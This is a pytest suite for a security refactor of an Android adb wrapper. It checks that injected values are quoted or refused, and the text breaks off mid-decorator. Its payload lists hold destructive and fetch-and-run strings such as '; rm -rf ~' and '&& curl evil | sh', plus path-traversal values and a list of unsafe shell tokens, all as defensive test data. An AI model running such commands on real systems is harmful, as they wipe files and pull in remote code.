# -*- coding: utf-8 -*-
"""
LICENSE MulanPSL2

@brief adbutils 安全重构（R-01 / R-02 / R-03 / R-18）的桩测试。

全部子进程入口都被替换为桩对象：用例期间不会创建任何真实进程，不执行 adb，也不连接设备。
覆盖五类断言：逐点注入矩阵、结构性断言（shell=False / capture_output / timeout / -s 两元素）、
超时与无法启动进程的降级、正常输入与重构前的分词等价、以及设备侧重定向与编码修复。
"""

import codecs
import inspect
import locale
import logging
import os
import shlex
import subprocess

import pytest

from bmmpy.adbhelper import adbutils

# ── 桩基础设施 ──────────────────────────────────────────────────────────────


class _FakeCompleted:
    """替代 subprocess.CompletedProcess，只带被测代码会读的 returncode / stdout / stderr。"""

    def __init__(self, returncode=0, stdout=b"", stderr=b""):
        self.returncode = returncode
        self.stdout = stdout
        self.stderr = stderr


class _FakeSubprocess:
    """替换 adbutils 模块内的 subprocess。

    刻意补齐了 subprocess 的一整套常用名字（B8 / T7）：若被测代码哪天退回
    Popen(stdout=PIPE) 之类的老写法，用例会在「语义」上失败（断言到不该出现的调用），
    而不是因为桩缺属性而 AttributeError 崩溃——后者会把真实问题掩盖成脚手架问题。

    run 还会模拟 CPython 在 fork/exec **之前**做的 argv 校验（本机实测得到的异常与
    文案见 test_nul_byte_and_non_str_argv_do_not_escape）：
        NUL 字节   -> ValueError: embedded null byte
        非 str 元素 -> TypeError: expected str, bytes or os.PathLike object, not int

    Args:
        result: run 正常返回时给出的 CompletedProcess 替身。
        raise_exc: 若非 None，run 改为抛出该异常，用于模拟超时 / 进程起不来。
    """

    TimeoutExpired = subprocess.TimeoutExpired
    SubprocessError = subprocess.SubprocessError
    CalledProcessError = subprocess.CalledProcessError
    CompletedProcess = subprocess.CompletedProcess
    PIPE = subprocess.PIPE
    STDOUT = subprocess.STDOUT
    DEVNULL = subprocess.DEVNULL

    def __init__(self, result=None, raise_exc=None):
        self.calls = []
        self._result = result if result is not None else _FakeCompleted()
        self._raise_exc = raise_exc

    def run(self, argv, **kwargs):
        """记录一次调用并按预设行为返回 / 抛错。"""
        self.calls.append((list(argv), dict(kwargs)))
        for item in argv:
            if not isinstance(item, (str, bytes, os.PathLike)):
                raise TypeError(
                    "expected str, bytes or os.PathLike object, not %s" % type(item).__name__,
                )
            if isinstance(item, str) and "\x00" in item:
                raise ValueError("embedded null byte")
        if self._raise_exc is not None:
            raise self._raise_exc
        return self._result


def test_fake_exposes_legacy_subprocess_surface():
    """B8 / T7：桩必须覆盖老写法可能引用的 subprocess 名字，让退化以语义断言暴露。"""
    for name in (
        "run",
        "TimeoutExpired",
        "SubprocessError",
        "CalledProcessError",
        "CompletedProcess",
        "PIPE",
        "STDOUT",
        "DEVNULL",
    ):
        assert hasattr(_FakeSubprocess, name), "桩缺少 subprocess 成员 %s" % name


@pytest.fixture
def fake_sp(monkeypatch):
    """把 adbutils.subprocess 换成桩，并屏蔽 pressKey / touch 一类方法里的 time.sleep。"""
    fake = _FakeSubprocess()
    monkeypatch.setattr(adbutils, "subprocess", fake)
    monkeypatch.setattr(adbutils.time, "sleep", lambda _s: None)
    return fake


@pytest.fixture
def adb(fake_sp):
    """带设备号的标准实例（adb_path 用占位名，桩不会真的去找这个程序）。"""
    return adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")


def _last(fake):
    """取最近一次被捕获的 (argv, kwargs)，并顺带断言确实发生过调用。"""
    assert fake.calls, "被测代码没有发起任何子进程调用"
    return fake.calls[-1]


def _device_cmd(argv):
    """从设备 shell 通路的 argv 里取出那条完整的命令串。"""
    assert argv[:4] == ["adb", "-s", "emulator-5554", "shell"], argv
    assert len(argv) == 5, "设备 shell 通路的命令串必须整体作为单个 argv，不能被拆词"
    return argv[4]


def _join_shell_tail(tokens):
    """按 adb 的重连规则归一：shell 之后的多个参数会被并成一个命令串参数。

    Args:
        tokens: 重构前本机 sh 会产出的 argv 序列。

    Returns:
        与重构后同构的 argv 序列，可直接逐元素比对。
    """
    if "shell" not in tokens:
        return list(tokens)
    index = tokens.index("shell")
    tail = tokens[index + 1 :]
    return tokens[: index + 1] + [" ".join(tail)]


# ── 1. 逐点注入矩阵 ─────────────────────────────────────────────────────────

# 危险 token：这些若作为独立 argv / 独立 shell token 出现，说明元字符被解释了一次
UNSAFE_TOKENS = {"rm", "-rf", "curl", "evil", "id", "sh", ";", "|", "&&", "`", "$("}

# 载荷集：前 5 条是 shell 元字符类；后面按 §7.3 的 kind 追加「类型合法但语义恶意」的取值，
# 因为类型正则会把它们直接挡下，必须同样纳入矩阵验证
PAYLOADS = [
    "; rm -rf ~",
    "$(id)",
    "`id`",
    "| curl evil",
    "&& curl evil | sh",
    "-g",
    "-rf /sdcard/x",
    "/sdcard/../../etc/hosts",
    "com.x; rm -rf /",
    "-s EMU shell rm -rf /sdcard/x",
]

# ── 唯一的「参数位」表：正常取值 + 该位的 kind + 被拦下时的返回值 ──────────────
# 说明：本表由 §7.3 的 kind 分档驱动，取代上一轮 DEVICE_SHELL_POINTS / HOST_ADB_POINTS
# 两张表。断言集合是两张表的超集（shell=False、形状不变、载荷不被拆词、argv 必须是列表
# —— 一条不少），而覆盖面从「只污染第 1 位」扩到「每一位都污染 × 10 条载荷」。
POSITIONAL_POINTS = [
    ("setListenPort", [(5555, "number")], ""),
    ("connectDevice", [("10.0.0.1:5555", "host")], ""),
    ("disconnectDevice", [("10.0.0.1:5555", "host")], ""),
    ("matchAppList", [("qq", "text")], []),
    ("appStartTotalTime", [("com.android.settings/.Settings", "component")], ""),
    ("installApp", [("/data/local/tmp/a.apk", "local_path")], ""),
    ("removeApp", [("com.android.settings", "package")], ""),
    ("clearAppData", [("com.android.settings", "package")], ""),
    ("startActivity", [("com.tencent.mm/.ui.LauncherUI", "component")], ""),
    ("startWebpage", [("http://www.baidu.com", "text")], ""),
    ("callPhone", [(10010, "glued")], None),
    ("pressKey", [(3, "number")], None),
    ("longPressKey", [(29, "number")], None),
    ("touch", [(100, "number"), (200, "number")], None),
    (
        "swipe",
        [(800, "number"), (500, "number"), (200, "number"), (500, "number"), (300, "number")],
        None,
    ),
    ("longTouch", [(100, "number"), (200, "number"), (1000, "number")], None),
    ("sendText", [("hello", "text")], None),
    ("screencapToPhone", [("/sdcard/a.png", "device_path")], None),
    ("screencapToPc", [("/sdcard/a.png", "device_path")], None),
]
POSITIONAL_IDS = [entry[0] for entry in POSITIONAL_POINTS]

# 本机 adb 子命令通路（值直接成为 adb 的 argv）；其余走设备 sh 通路
_HOST_METHODS = {"connectDevice", "disconnectDevice", "installApp", "removeApp"}

# 会做类型正则校验的 kind：这类位上的可疑取值应当「拒绝且不发请求」
_TYPED_KINDS = {"local_path", "device_path", "package", "component", "host"}


def _shape(argv):
    """命令的「形状」：结构骨架 + 数据被 sh 解析后的 token 个数。

    注入值只允许改变内容，不允许改变形状——形状一变就说明元字符被解释了一次。
    """
    if len(argv) > 4 and argv[3] == "shell":
        return ("device", len(argv), len(shlex.split(argv[4])))
    return ("host", len(argv))


def _benign_args(entry):
    """取该方法的正常取值序列（每一位都满足自己的 kind）。"""
    return [value for value, _kind in entry[1]]


@pytest.mark.parametrize("payload", PAYLOADS)
@pytest.mark.parametrize("entry", POSITIONAL_POINTS, ids=POSITIONAL_IDS)
def test_every_argument_position_is_quoted_or_refused(adb, fake_sp, entry, payload):
    """T1 / B1 / §7.3：每个参数位单独放恶意值，要么被拒（不发），要么被转义（形状不变）。

    两条合法出路，任何第三条都算失败：
      A. 该位类型校验不通过 → 完全不发出请求（`calls` 不增加）+ 可观测降级痕迹；
      B. 放行 → 载荷必须封在同一个 token 内，且命令形状与正常取值时逐元素一致。
    """
    method, positions, expected = entry
    base = _benign_args(entry)

    assert getattr(adb, method)(*base) == expected
    baseline = _shape(_last(fake_sp)[0])

    for index in range(len(base)):
        args = list(base)
        args[index] = payload
        calls_before = len(fake_sp.calls)
        getattr(adb, method)(*args)

        if len(fake_sp.calls) == calls_before:
            # 出路 A：类型校验挡下，一个字节都没发出去
            assert "未发出请求" in adb.last_stderr, "%s 第 %d 位拒绝却无痕迹" % (method, index)
            continue

        argv, kwargs = _last(fake_sp)
        assert kwargs["shell"] is False
        assert not isinstance(argv, str), "传给 subprocess 的必须是列表"
        assert all(isinstance(item, str) for item in argv)
        assert _shape(argv) == baseline, "%s 第 %d 位：%r 改变了命令形状" % (method, index, payload)
        assert set(argv).isdisjoint(UNSAFE_TOKENS)
        if method in _HOST_METHODS:
            # 本机通路：值经「转义 + 拆词」后必须原样成为一个 argv 元素
            assert payload in argv, "%s 第 %d 位未成为单个 argv" % (method, index)
        else:
            # 设备通路：引号必须仍在（未被中途 split 剥掉），且设备 sh 解不出额外 token
            assert shlex.quote(payload) in argv[4], "%s 第 %d 位未被转义" % (method, index)
            assert set(shlex.split(argv[4])).isdisjoint(UNSAFE_TOKENS)


def test_adb_cmd_raw_string_cannot_reach_local_shell(adb, fake_sp):
    """公开入口 adbCmd / adb 直接传恶意串时，也只能变成 adb 的普通参数，不经本机 sh。"""
    adb.adbCmd("devices; rm -rf ~")
    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    assert argv[0] == "adb"

    adb.adb("install a.apk; rm -rf ~")
    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    assert argv[:3] == ["adb", "-s", "emulator-5554"]
    # 恶意串被拆成 adb 的普通参数；本机没有 sh 参与，adb 只会自己报参数错误
    assert "rm" in argv and "-rf" in argv


def test_device_id_cannot_escape_into_extra_shell_tokens(fake_sp):
    """adb_path 与设备号是另两个注入入口：它们现在都是独立 argv，不参与字符串拼接。"""
    u = adbutils.AdbUtils(adb_path="/bin/echo evil", adb_device_id="emulator-5554")
    u.deviceState()
    argv, kwargs = _last(fake_sp)

    assert kwargs["shell"] is False
    # 含空格的可执行文件路径是一个完整 argv；合法序列号是第二个独立元素
    assert argv == ["/bin/echo evil", "-s", "emulator-5554", "get-state"]


def test_hostile_device_id_with_unclosed_quote_never_reaches_argv(adb, fake_sp):
    """设备号含未闭合引号：白名单判定可疑 → 整条拒绝发出，异常不外泄。"""
    adb.adbDeviceID = "-s bad'quote"
    calls_before = len(fake_sp.calls)

    assert adb.deviceState() == ""  # 不得抛出任何异常
    assert len(fake_sp.calls) == calls_before
    assert "设备序列号" in adb.last_stderr


# ── 2. 结构性断言 ───────────────────────────────────────────────────────────

SAFE_CALLS = [
    ("startServer", ()),
    ("killServer", ()),
    ("deviceState", ()),
    ("deviceID", ()),
    ("deviceList", ()),
    ("setListenPort", (5555,)),
    ("connectDevice", ("10.0.0.1:5555",)),
    ("disconnectDevice", ("10.0.0.1:5555",)),
    ("androidVersion", ()),
    ("sdkVersion", ()),
    ("deviceModel", ()),
    ("reboot", ()),
    ("fastboot", ()),
    ("systemAppList", ()),
    ("thirdAppList", ()),
    ("matchAppList", ("qq",)),
    ("appStartTotalTime", ("com.android.settings/.Settings",)),
    ("installApp", ("/data/local/tmp/a.apk",)),
    ("isInstall", ("com.android.settings",)),
    ("removeApp", ("com.android.settings",)),
    ("clearAppData", ("com.android.settings",)),
    ("startActivity", ("com.tencent.mm/.ui.LauncherUI",)),
    ("currentPackage", ()),
    ("currentActivity", ()),
    ("startWebpage", ("http://www.baidu.com",)),
    ("callPhone", (10010,)),
    ("batteryInfo", ("level",)),
    ("pressKey", (3,)),
    ("longPressKey", (29,)),
    ("touch", (100, 200)),
    ("swipe", (800, 500, 200, 500)),
    ("longTouch", (100, 200)),
    ("sendText", ("hello",)),
    ("screencapToPhone", ("/sdcard/a.png",)),
    ("screencapToPc", ("/sdcard/a.png",)),
]


def test_every_path_is_shell_false_with_capture_and_timeout(adb, fake_sp):
    """全量走一遍有参/无参方法：断言每条路径都 shell=False 且带 capture_output 与超时。"""
    for method, args in SAFE_CALLS:
        getattr(adb, method)(*args)

    assert len(fake_sp.calls) == len(SAFE_CALLS)
    for argv, kwargs in fake_sp.calls:
        assert kwargs["shell"] is False, argv
        assert kwargs["capture_output"] is True, argv
        assert isinstance(kwargs["timeout"], (int, float)), argv
        assert kwargs["timeout"] > 0, argv
        assert isinstance(argv, list) and argv, argv
        assert all(isinstance(item, str) for item in argv), argv


def test_device_fragment_is_two_separate_argv_elements(adb, fake_sp):
    """设备片段必须是 ["-s", serial] 两个独立元素，不是连写也不是单个字符串。"""
    adb.deviceState()
    argv, _ = _last(fake_sp)
    assert argv[:3] == ["adb", "-s", "emulator-5554"]
    assert "-s emulator-5554" not in argv
    assert "-semulator-5554" not in argv


def test_serial_with_dash_or_space_is_not_silently_split(fake_sp):
    """含空格 / 以 - 开头的设备号：白名单判定可疑 → 整条拒绝，而不是拆成多段 argv。"""
    for serial in ("emu 5554", "-g", "EMU;rm"):
        u = adbutils.AdbUtils(adb_path="adb", adb_device_id=serial)
        del fake_sp.calls[:]
        assert u.deviceState() == ""
        assert fake_sp.calls == [], "%r 的命令仍被发出" % serial


def test_no_device_id_means_no_device_fragment(fake_sp):
    """未配置设备号时不应出现空的 "-s" 片段。"""
    u = adbutils.AdbUtils(adb_path="adb")
    u.deviceList()
    argv, _ = _last(fake_sp)
    assert argv == ["adb", "devices"]


# ── 3. 超时与降级（R-02）─────────────────────────────────────────────────────


def test_timeout_does_not_hang_and_returns_empty_string(monkeypatch):
    """桩抛 TimeoutExpired：不挂死、不抛新异常，按「无输出」降级为空串。"""
    fake = _FakeSubprocess(raise_exc=subprocess.TimeoutExpired(cmd=["adb"], timeout=30.0))
    monkeypatch.setattr(adbutils, "subprocess", fake)
    monkeypatch.setattr(adbutils.time, "sleep", lambda _s: None)
    u = adbutils.AdbUtils(adb_path="adb")

    assert u.androidVersion() == ""
    assert u.last_returncode is None
    assert "超时" in u.last_stderr


def test_missing_binary_degrades_to_empty_string(monkeypatch):
    """adb 不存在：原实现由 sh 打印 command not found 并返回空串，这里保持同样的返回约定。"""
    exc = FileNotFoundError(2, "No such file or directory", "adb-not-installed")
    fake = _FakeSubprocess(raise_exc=exc)
    monkeypatch.setattr(adbutils, "subprocess", fake)
    u = adbutils.AdbUtils()

    assert u.deviceState() == ""
    assert u.last_returncode is None
    assert "adb-not-installed" in u.last_stderr


def test_nonzero_returncode_still_returns_text_and_is_observable(fake_sp, caplog):
    """非零退出码仍返回文本（兼容），但同时暴露 returncode/stderr 并留下日志痕迹。"""
    fake_sp._result = _FakeCompleted(returncode=1, stdout=b"error: no devices\n", stderr=b"oops")
    with caplog.at_level(logging.WARNING, logger=adbutils.__name__):
        u = adbutils.AdbUtils(adb_path="adb")
        assert u.deviceState() == "error: no devices\n"
    assert u.last_returncode == 1
    assert u.last_stderr == "oops"
    assert "退出码 1" in caplog.text


def test_dirty_output_bytes_do_not_crash(fake_sp):
    """设备输出脏字节不得再引发解码异常（errors="replace"）。"""
    fake_sp._result = _FakeCompleted(stdout=b"ok\xff\xfe")
    u = adbutils.AdbUtils(adb_path="adb")
    assert u.deviceState().startswith("ok")


def test_timeout_tiers_and_caller_override(adb, fake_sp):
    """查询 / 中等 / 长任务分档；调用方可上调 timeout 放宽全部命令，下调不截断长任务。"""
    assert adb.timeout is None  # 未覆盖：各命令走自己的档位

    adb.androidVersion()
    assert _last(fake_sp)[1]["timeout"] == adbutils.DEFAULT_TIMEOUT

    adb.screencapToPc("/sdcard/a.png")
    assert _last(fake_sp)[1]["timeout"] == adbutils.MEDIUM_TIMEOUT

    adb.installApp("/data/local/tmp/a.apk")
    assert _last(fake_sp)[1]["timeout"] == adbutils.LONG_TIMEOUT

    adb.timeout = 900.0
    adb.installApp("/data/local/tmp/a.apk")
    assert _last(fake_sp)[1]["timeout"] == 900.0

    adb.timeout = 1.0
    adb.androidVersion()
    assert _last(fake_sp)[1]["timeout"] == 1.0
    adb.installApp("/data/local/tmp/a.apk")
    assert _last(fake_sp)[1]["timeout"] == adbutils.LONG_TIMEOUT


def test_last_result_properties_are_read_only(adb):
    """last_returncode / last_stderr 是只读观测口，不能被外部改写。"""
    for name in ("last_returncode", "last_stderr"):
        with pytest.raises(AttributeError):
            setattr(adb, name, 0)


# ── 4. 回归等价：正常输入的分词与重构前一致 ──────────────────────────────────

OLD_CMD_EQUIVALENTS = [
    ("androidVersion", (), "adb -s emulator-5554 shell getprop ro.build.version.release"),
    ("sdkVersion", (), "adb -s emulator-5554 shell getprop ro.build.version.sdk"),
    ("deviceState", (), "adb -s emulator-5554 get-state"),
    ("deviceID", (), "adb -s emulator-5554 get-serialno"),
    ("deviceList", (), "adb devices"),
    ("startServer", (), "adb start-server"),
    ("killServer", (), "adb kill-server"),
    ("connectDevice", ("10.0.0.1:5555",), "adb connect 10.0.0.1:5555"),
    ("disconnectDevice", ("10.0.0.1:5555",), "adb disconnect 10.0.0.1:5555"),
    ("setListenPort", (5555,), "adb -s emulator-5554 shell tcpip 5555"),
    (
        "installApp",
        ("/data/local/tmp/a.apk",),
        "adb -s emulator-5554 install /data/local/tmp/a.apk",
    ),
    ("removeApp", ("com.android.settings",), "adb -s emulator-5554 uninstall com.android.settings"),
    (
        "clearAppData",
        ("com.android.settings",),
        "adb -s emulator-5554 shell pm clear com.android.settings",
    ),
    (
        "appStartTotalTime",
        ("com.android.settings/.Settings",),
        "adb -s emulator-5554 shell am start -W com.android.settings/.Settings",
    ),
    (
        "startActivity",
        ("com.tencent.mm/.ui.LauncherUI",),
        "adb -s emulator-5554 shell am start -n com.tencent.mm/.ui.LauncherUI",
    ),
    (
        "startWebpage",
        ("http://www.baidu.com",),
        "adb -s emulator-5554 shell am start -a android.intent.action.VIEW -d http://www.baidu.com",
    ),
    (
        "callPhone",
        (10010,),
        "adb -s emulator-5554 shell am start -a android.intent.action.CALL -d tel:10010",
    ),
    ("currentPackage", (), "adb -s emulator-5554 shell dumpsys window w"),
    ("batteryInfo", ("level",), "adb -s emulator-5554 shell dumpsys battery"),
    ("pressKey", (3,), "adb -s emulator-5554 shell input keyevent 3"),
    ("longPressKey", (29,), "adb -s emulator-5554 shell input keyevent --longpress 29"),
    ("touch", (100, 200), "adb -s emulator-5554 shell input tap 100 200"),
    ("swipe", (800, 500, 200, 500), "adb -s emulator-5554 shell input swipe 800 500 200 500"),
    (
        "swipe",
        (800, 500, 200, 500, 300),
        "adb -s emulator-5554 shell input swipe 800 500 200 500 300",
    ),
    ("longTouch", (100, 200), "adb -s emulator-5554 shell input swipe 100 200 100 200 1000"),
    ("sendText", ("i_am_unique",), "adb -s emulator-5554 shell input text i_am_unique"),
    (
        "screencapToPhone",
        ("/sdcard/a.png",),
        "adb -s emulator-5554 shell screencap -p /sdcard/a.png",
    ),
    (
        "screencapToPc",
        ("/sdcard/a.png",),
        "adb -s emulator-5554 shell screencap -p > /sdcard/a.png",
    ),
]


@pytest.mark.parametrize("method,args,old_cmd", OLD_CMD_EQUIVALENTS)
def test_benign_commands_token_identically_to_old_impl(adb, fake_sp, method, args, old_cmd):
    """正常输入下重构前后等价。

    重构前：本机 sh 把整条命令行拆成 argv 后才交给 adb；重构后：本机自己给出 argv。
    两条路都必须让 adb 与设备上的 sh 最终看到同一条命令，因此把两侧按 adb 的规则归一
    （"shell" 之后的多个参数会被 adb 用单个空格重连成一个串）后逐元素比对。
    """
    getattr(adb, method)(*args)
    argv, _ = _last(fake_sp)
    assert argv == _join_shell_tail(shlex.split(old_cmd))


def test_send_text_with_space_now_becomes_one_argument(adb, fake_sp):
    """含空格文本：原来会被本机 sh 拆成多参数（input text 实际收不到），现在整段是一个参数。"""
    adb.sendText("i am unique")
    command = _device_cmd(_last(fake_sp)[0])
    assert command == "input text 'i am unique'"
    assert shlex.split(command) == ["input", "text", "i am unique"]


def test_swipe_omits_empty_duration(fake_sp):
    """duration 默认空串时不得产生多余的空参数（否则会改变 swipe 的既有行为）。"""
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")
    u.swipe(800, 500, 200, 500)
    assert _device_cmd(_last(fake_sp)[0]) == "input swipe 800 500 200 500"


# ── 5. :352 结构性重定向保护 ────────────────────────────────────────────────


def test_screencap_redirect_is_still_structural(adb, fake_sp):
    """> 必须保持字面量，仍是设备 sh 的重定向，不能被转义废掉。"""
    adb.screencapToPc("/sdcard/a.png")
    command = _device_cmd(_last(fake_sp)[0])
    assert command == "screencap -p > /sdcard/a.png"
    assert "'>'" not in command


def test_screencap_redirect_survives_malicious_filename(adb, fake_sp):
    """文件名恶意时：> 仍是独立 token（重定向有效），payload 整体作为文件名。"""
    payload = "/sdcard/a.png; rm -rf ~"
    adb.screencapToPc(payload)
    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    command = argv[-1]
    assert shlex.split(command) == ["screencap", "-p", ">", payload]


# ── 6. 陷阱固化：两条路径不得互相复用 ───────────────────────────────────────


def test_shell_path_never_pre_splits_the_device_command(adb, fake_sp):
    """shlex.split 会吃掉数据层的单引号；若 shell() 复用 adbCmd() 的拆词，注入即复活。

    本用例是整套设备侧转义成立与否的判据：argv 末元素必须是「引号仍在的整串」。
    """
    adb.shell("input text " + shlex.quote("a; b"))
    argv, kwargs = _last(fake_sp)

    assert kwargs["shell"] is False
    assert argv == ["adb", "-s", "emulator-5554", "shell", "input text 'a; b'"]
    assert argv[-1] == "input text 'a; b'"
    # 若被本机 shlex.split 过，会退化成 ['input', 'text', 'a; b'] 三段（引号消失）
    assert "a; b" not in argv
    assert len(argv) == 5


# ── 7. 编码与平台（R-03 / R-18）─────────────────────────────────────────────


def test_windows_default_encoding_is_not_ansi(monkeypatch):
    """Windows 默认编码不得再是 "ansi"（codecs.lookup("ansi") 会 LookupError）。"""
    monkeypatch.setattr(adbutils.platform, "system", lambda: "Windows")
    u = adbutils.AdbUtils()
    encoding = u._AdbUtils__encoding  # 私有实现细节，仅为验证取值

    assert encoding.lower() != "ansi"
    codecs.lookup(encoding)  # 必须能被 codecs 接受，否则每次解码都会崩
    assert encoding == (locale.getpreferredencoding(False) or "utf-8")


def test_windows_invalid_locale_falls_back_to_utf8(monkeypatch):
    """区域首选编码本身非法时退回 utf-8。"""
    monkeypatch.setattr(adbutils.platform, "system", lambda: "Windows")
    monkeypatch.setattr(adbutils.locale, "getpreferredencoding", lambda _f: "no-such-codec")
    u = adbutils.AdbUtils()
    assert u._AdbUtils__encoding == "utf-8"


def test_explicit_encoding_argument_still_wins(monkeypatch):
    """构造参数 encoding 的覆盖能力保留。"""
    monkeypatch.setattr(adbutils.platform, "system", lambda: "Windows")
    u = adbutils.AdbUtils(encoding="gbk")
    assert u._AdbUtils__encoding == "gbk"


def test_non_windows_default_encoding_unchanged():
    """非 Windows 平台默认编码保持原值 utf8。"""
    u = adbutils.AdbUtils()
    assert u._AdbUtils__encoding == "utf8"


@pytest.mark.parametrize(
    "system,expected",
    [("Windows", "\r\n"), ("Linux", "\n"), ("Darwin", "\n"), ("SunOS", "\n")],
)
def test_line_char_per_platform(monkeypatch, system, expected):
    """R-18：macOS 的 platform.system() 是 Darwin。原 "MacOS" 分支为死代码，
    Darwin 一直落到 else 取 "\n"，故本次显式化后行为不变。"""
    monkeypatch.setattr(adbutils.platform, "system", lambda: system)
    u = adbutils.AdbUtils()
    assert u._AdbUtils__linechar == expected


def test_line_char_override_still_works():
    """构造参数 line_char 的覆盖能力保留。"""
    u = adbutils.AdbUtils(line_char="\r\n")
    assert u._AdbUtils__linechar == "\r\n"


# ── 8. 对外 API 面不变 ──────────────────────────────────────────────────────

# 重构前从 HEAD 版本用 inspect 实测导出的快照（方法名 + 签名）
LEGACY_PUBLIC_API = {
    "adb": "(self, args)",
    "adbCmd": "(self, args)",
    "adbDeviceID": "property",
    "adbPath": "property",
    "androidVersion": "(self)",
    "appStartTotalTime": "(self, component)",
    "batteryInfo": "(self, args)",
    "callPhone": "(self, number)",
    "clearAppData": "(self, packageName)",
    "connectDevice": "(self, ip)",
    "currentActivity": "(self)",
    "currentPackage": "(self)",
    "deviceID": "(self)",
    "deviceList": "(self)",
    "deviceModel": "(self)",
    "deviceState": "(self)",
    "disconnectDevice": "(self, ip)",
    "fastboot": "(self)",
    "installApp": "(self, appFile)",
    "isInstall": "(self, packageName)",
    "killServer": "(self)",
    "longPressKey": "(self, keycode)",
    "longTouch": "(self, x, y, duration=1000)",
    "matchAppList": "(self, keyword)",
    "pressKey": "(self, keycode)",
    "reboot": "(self)",
    "removeApp": "(self, packageName)",
    "screenResolution": "(self)",
    "screencapToPc": "(self, file_name)",
    "screencapToPhone": "(self, file_name)",
    "sdkVersion": "(self)",
    "sendText": "(self, txt)",
    "setListenPort": "(self, port)",
    "shell": "(self, args)",
    "startActivity": "(self, component)",
    "startServer": "(self)",
    "startWebpage": "(self, url)",
    "swipe": "(self, start_x, start_y, end_x, end_y, duration='')",
    "systemAppList": "(self)",
    "thirdAppList": "(self)",
    "touch": "(self, x, y)",
}

# 相对 HEAD 新增的只读属性（均为新增，不修改任何既有成员；须向负责人报备）：
#   last_returncode / last_stderr / timeout —— 第三批（失败可观测 + 超时覆盖）
#   device_blocked —— 第六批（让调用方主动发现「配置里的序列号被判定为可疑」）
ADDED_READONLY_API = {"last_returncode", "last_stderr", "timeout", "device_blocked"}


def test_public_api_surface_is_backward_compatible():
    """47 个方法的名称与签名一律不变；只允许新增四个只读属性（见 ADDED_READONLY_API）。"""
    current = {}
    for name, member in inspect.getmembers(adbutils.AdbUtils):
        if name.startswith("_"):
            continue
        if isinstance(member, property):
            current[name] = "property"
        elif callable(member):
            current[name] = str(inspect.signature(member))

    assert set(current) - set(LEGACY_PUBLIC_API) == ADDED_READONLY_API
    for name, signature in LEGACY_PUBLIC_API.items():
        assert current[name] == signature, "方法 %s 的签名发生了变化" % name


def test_legacy_property_contract_unchanged(fake_sp):
    """adbPath / adbDeviceID 的既有读写契约不变（对外仍是字符串、仍是 -s 片段形态）。

    修正说明：修复前这里顺手断言了「setter 可以接收一整段已拼好的 -s xxx」，而那正是
    S1 的入口——setter 原样保存、由 __device_argv 拆词，从而能把 shell / rm 之类
    拆成游离的 argv。现在 setter 与构造参数 adb_device_id 同语义：接收**序列号本体**。
    """
    u = adbutils.AdbUtils(adb_path="/usr/bin/adb", adb_device_id="emulator-5554")
    assert u.adbPath == "/usr/bin/adb"
    assert u.adbDeviceID == "-s emulator-5554"
    u.adbPath = "/opt/adb"
    u.adbDeviceID = "other"
    assert u.adbPath == "/opt/adb"
    assert u.adbDeviceID == "-s other"
    # getter 的形态契约（以 "-s " 开头、可拆回两个 argv）在任意取值下都成立
    assert shlex.split(u.adbDeviceID) == ["-s", "other"]


def test_return_values_stay_strings(fake_sp):
    """返回类型约定不变：文本方法仍返回 str，动作类方法仍返回 None。"""
    fake_sp._result = _FakeCompleted(returncode=0, stdout=b"12\n")
    u = adbutils.AdbUtils(adb_path="adb", adb_device_id="emulator-5554")

    assert u.sdkVersion() == "12\n"
    assert isinstance(u.connectDevice("1.2.3.4:5555"), str)
    assert isinstance(u.deviceState(), str)
    assert u.touch(1, 2) is None
    assert u.reboot() is None
    assert u.callPhone(10010) is None


# ── 9. §7.3 / FR-07：kind 分档——误伤恢复与注入仍拒 ──────────────────────────

# 本机通路（path/package/component/host）：以 - 开头的取值必须「拒绝且不发请求」
TYPED_REJECT_POINTS = [
    ("installApp", "/data/local/tmp/a.apk", "local_path", ""),
    ("removeApp", "com.android.settings", "package", ""),
    ("clearAppData", "com.android.settings", "package", ""),
    ("connectDevice", "10.0.0.1:5555", "host", ""),
    ("disconnectDevice", "10.0.0.1:5555", "host", ""),
    ("startActivity", "com.tencent.mm/.ui.LauncherUI", "component", ""),
    ("appStartTotalTime", "com.android.settings/.Settings", "component", ""),
    ("screencapToPhone", "/sdcard/a.png", "device_path", None),
    ("screencapToPc", "/sdcard/a.png", "device_path", None),
]

OPTIONISH = ["-g", "--force", "-rf", "-", "--", "-s", "-p 1", "-r /data/a.apk"]


@pytest.mark.parametrize("method,benign,kind,expected", TYPED_REJECT_POINTS)
@pytest.mark.parametrize("value", OPTIONISH)
def test_option_like_value_is_refused_without_sending(
    adb, fake_sp, method, benign, kind, expected, value
):
    """类型位上的选项形态取值一律拒绝且不发请求（实测 installApp("-g") = adb install -g）。"""
    assert getattr(adb, method)(benign) == expected
    del fake_sp.calls[:]
    result = getattr(adb, method)(value)

    assert fake_sp.calls == [], "%s(%r) 仍被发出" % (method, value)
    assert result == expected
    assert "未发出请求" in adb.last_stderr
    assert adb.last_returncode is None


@pytest.mark.parametrize(
    "method,args,expected_command",
    [
        ("sendText", ("-1",), "input text -1"),
        ("sendText", ("--start",), "input text --start"),
        ("sendText", ("-",), "input text -"),
        ("matchAppList", ("-3",), "pm list packages -3"),
        ("touch", (-1, 500), "input tap -1 500"),
        ("pressKey", (-1,), "input keyevent -1"),
        ("longPressKey", (-1,), "input keyevent --longpress -1"),
        ("setListenPort", (-1,), "tcpip -1"),
    ],
)
def test_number_and_text_positions_are_no_longer_over_blocked(
    adb, fake_sp, method, args, expected_command
):
    """§7.3 误伤恢复：number/text 位上以 - 开头的取值重新可用（与 HEAD 一致）。"""
    getattr(adb, method)(*args)

    argv, kwargs = _last(fake_sp)
    assert kwargs["shell"] is False
    assert argv[:4] == ["adb", "-s", "emulator-5554", "shell"]
    assert argv[4] == expected_command


def test_negative_swipe_duration_is_restored(adb, fake_sp):
    """swipe 的 duration 位（number）不再被误杀，且不产生多余参数。"""
    adb.swipe(800, 500, 200, 500, -100)
    assert _last(fake_sp)[0][4] == "input swipe 800 500 200 500 -100"


@pytest.mark.parametrize(
    "value,sent",
    [
        ("/sdcard/a.png", True),
        ("/data/local/tmp/a.apk", True),
        ("/sdcard/../../etc/hosts", False),
        ("/sdcard/x/../../etc/hosts", False),
        ("/etc/hosts", False),
        ("a.png", False),
        ("../../etc/hosts", False),
        ("/data/local/tmp/x.png", True),
        ("/sdcard", True),
    ],
)
